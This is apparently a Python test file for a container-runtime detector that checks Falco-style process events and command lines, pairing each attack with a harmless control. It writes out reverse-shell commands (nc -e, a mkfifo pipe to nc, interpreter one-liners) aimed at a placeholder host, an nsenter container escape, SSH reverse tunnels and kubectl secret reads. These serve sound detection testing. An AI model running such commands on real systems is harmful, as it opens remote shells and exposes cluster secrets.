"""Command lines that are an attack and still read contained (G573-G578).

A shell, a network tool or an interpreter decides only in a read-only or shell-less image (G515). These shapes are
not that: they are the attack itself, in an ordinary image, and under a Falco rule of the operator's own at Notice.

The twin of each one is the same program doing a harmless job, and that stays a note.
"""

from __future__ import annotations

from typing import Any

from tests.test_containment_process_drift import _docs, _exec, _kinds
from tests.test_containment_process_drift import _run as _processes
from tests.test_containment_process_drift import _web as _workload
from tests.test_containment_sensors import _falco, _run, _web

Doc = dict[str, Any]
IMAGE = "example.invalid/app:1"


def _notice(**fields: Any) -> Doc:
    event = _falco("Notice", rule="ops: command audit")
    event["output_fields"] |= {"evt.type": "execve", "proc.tty": 0, **fields}
    return event


def _decides(binary: str, args: str) -> list[str]:
    report = _processes([_exec(binary, args=args)], _docs(IMAGE))
    return _kinds(report, deciding=True)


def _contained(binary: str, args: str) -> bool:
    report = _processes([_exec(binary, args=args)], _docs(IMAGE))
    return _workload(report)["verdict"] == "contained" and _kinds(report, deciding=True) == []


def test_busybox_nc_handed_a_shell_is_not_a_pass() -> None:
    args = "nc -e /bin/sh 203.0.113.5 4444"
    assert "handed-shell" in _decides("/bin/busybox", args)
    event = _notice(
        **{"proc.name": "busybox", "proc.exepath": "/bin/busybox", "proc.cmdline": f"busybox {args}"}
    )
    assert _web(_run([event]))["verdict"] != "contained"


def test_the_negative_control_busybox_nc_probing_stays_a_note() -> None:
    assert _contained("/bin/busybox", "nc -zv 10.1.2.3 443")
    event = _notice(
        **{
            "proc.name": "busybox",
            "proc.exepath": "/bin/busybox",
            "proc.cmdline": "busybox nc -zv 10.1.2.3 443",
        }
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_python_one_liner_that_runs_a_shell_is_not_a_pass() -> None:
    args = """-c 'import os; os.system("/bin/sh")'"""
    assert "interpreter-shell" in _decides("/usr/bin/python3", args)
    event = _notice(
        **{
            "proc.name": "python3",
            "proc.exepath": "/usr/bin/python3",
            "proc.cmdline": f"python3 {args}",
        }
    )
    assert _web(_run([event]))["verdict"] != "contained"


def test_perl_ruby_node_and_php_one_liners_are_the_same() -> None:
    cases = [
        ("/usr/bin/perl", """-e 'use IO::Socket;$s=IO::Socket::INET->new();exec "/bin/sh"'"""),
        ("/usr/bin/ruby", """-e 'require "pty"; PTY.spawn("/bin/sh")'"""),
        ("/usr/bin/node", """-e 'require("child_process").spawn("/bin/sh")'"""),
        ("/usr/bin/php", """-r 'shell_exec("/bin/sh");'"""),
    ]
    for binary, args in cases:
        assert "interpreter-shell" in _decides(binary, args), binary


def test_the_negative_control_an_interpreter_that_prints_stays_a_note() -> None:
    assert _contained("/usr/bin/python3", "-c 'print(1)'")
    assert _contained("/usr/bin/python3", """-c 'print("/bin/sh")'""")
    assert _contained("/usr/bin/node", "-e 'console.log(1)'")
    assert _contained("/usr/bin/python3", "/app/server.py")
    event = _notice(
        **{
            "proc.name": "python3",
            "proc.exepath": "/usr/bin/python3",
            "proc.cmdline": "python3 -c 'print(1)'",
        }
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_nsenter_into_another_namespace_is_not_a_pass() -> None:
    args = "-t 1 -m -u -i -n /bin/bash"
    assert "nsenter" in _decides("/usr/bin/nsenter", args)
    event = _notice(
        **{"proc.name": "nsenter", "proc.exepath": "/usr/bin/nsenter", "proc.cmdline": f"nsenter {args}"}
    )
    assert _web(_run([event]))["verdict"] != "contained"


def test_the_negative_control_nsenter_help_stays_a_note() -> None:
    assert _contained("/usr/bin/nsenter", "--help")
    event = _notice(
        **{"proc.name": "nsenter", "proc.exepath": "/usr/bin/nsenter", "proc.cmdline": "nsenter --help"}
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_ssh_reverse_tunnel_is_not_a_pass() -> None:
    args = "-R 4444:127.0.0.1:22 user@203.0.113.5"
    assert "ssh-reverse" in _decides("/usr/bin/ssh", args)
    assert "ssh-reverse" in _decides("/usr/bin/ssh", "-W 127.0.0.1:22 user@203.0.113.5")
    event = _notice(**{"proc.name": "ssh", "proc.exepath": "/usr/bin/ssh", "proc.cmdline": f"ssh {args}"})
    assert _web(_run([event]))["verdict"] != "contained"


def test_the_negative_control_ssh_to_a_host_stays_a_note() -> None:
    assert _contained("/usr/bin/ssh", "-o StrictHostKeyChecking=no -p 22 git@example.invalid")
    event = _notice(
        **{
            "proc.name": "ssh",
            "proc.exepath": "/usr/bin/ssh",
            "proc.cmdline": "ssh -o StrictHostKeyChecking=no git@example.invalid",
        }
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_a_shell_piped_to_nc_is_not_a_pass() -> None:
    args = " -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.5 4444'"
    assert "pipe-shell" in _decides("/bin/sh", args)
    event = _notice(
        **{"proc.name": "sh", "proc.exepath": "/bin/sh", "proc.cmdline": f"sh{args}", "proc.tty": 0}
    )
    assert _web(_run([event]))["verdict"] != "contained"


def test_the_negative_control_a_shell_piped_to_a_probe_stays_a_note() -> None:
    assert _contained("/bin/sh", "-c 'echo hi | nc -zv 10.1.2.3 443'")
    assert _contained("/bin/sh", "-c 'echo hi | wc -l'")
    event = _notice(
        **{
            "proc.name": "sh",
            "proc.exepath": "/bin/sh",
            "proc.cmdline": "sh -c 'echo hi | nc -zv 10.1.2.3 443'",
            "proc.tty": 0,
        }
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_kubectl_exec_from_the_pod_is_not_a_pass() -> None:
    assert "kube-client" in _decides("/usr/bin/kubectl", "exec -n shop web -- sh")
    assert "kube-client" in _decides("/usr/bin/oc", "get secrets")
    assert "kube-client" in _decides("/usr/bin/kubectl", "get --raw /api/v1/namespaces/shop/secrets/token")
    event = _notice(
        **{
            "proc.name": "kubectl",
            "proc.exepath": "/usr/bin/kubectl",
            "proc.cmdline": "kubectl exec -n shop web -- sh",
        }
    )
    assert _web(_run([event]))["verdict"] != "contained"


def test_the_negative_control_kubectl_version_stays_a_note() -> None:
    assert _contained("/usr/bin/kubectl", "version --client")
    assert _contained("/usr/bin/oc", "version")
    assert _contained("/usr/bin/kubectl", "get pods")
    event = _notice(
        **{
            "proc.name": "kubectl",
            "proc.exepath": "/usr/bin/kubectl",
            "proc.cmdline": "kubectl version --client",
        }
    )
    assert _web(_run([event]))["verdict"] == "contained"


def test_a_shell_wrapping_the_same_attacks_is_not_a_pass() -> None:
    assert "handed-shell" in _decides("/bin/sh", "-c 'nc -e /bin/sh 203.0.113.5 4444'")
    assert "ssh-reverse" in _decides("/bin/bash", "-c 'ssh -R 4444:127.0.0.1:22 user@203.0.113.5'")
    assert "kube-client" in _decides("/bin/sh", "-c 'kubectl get secret -n shop token'")
    assert _contained("/bin/sh", "-c 'echo -e /bin/sh'")
